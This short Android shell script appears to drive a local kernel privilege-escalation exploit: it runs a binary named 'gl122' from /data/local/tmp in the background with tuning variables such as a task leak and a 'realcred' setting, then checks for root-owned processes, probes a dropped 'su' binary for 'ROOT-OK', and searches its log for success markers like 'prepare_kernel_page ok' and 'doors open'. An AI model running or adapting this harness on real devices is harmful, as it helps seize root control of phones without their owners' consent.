#!/system/bin/sh
cd /data/local/tmp || exit 1
L=/data/local/tmp/exp3_$$.log
rm -f "$L"
(GHOSTLOCK_TASK_LEAK=1 GHOSTLOCK_MAX_ATTEMPTS=2 GHOSTLOCK_W2_SECOND=realcred \
 GHOSTLOCK_FLUSH=1 GHOSTLOCK_CHILD_EXIT_SECS=50 nohup ./gl122 >>"$L" 2>&1 </dev/null &)
sleep 58
echo "rootprocs=$(ps -A -o USER,NAME 2>/dev/null | grep -c '^root *gl')"
echo "rootprobe=[$(./su -c 'echo ROOT-OK' </dev/null 2>/dev/null | tail -1)]"
grep -aE 'route won|prepare_kernel_page ok|doors open|hook script' "$L" 2>/dev/null | tail -6
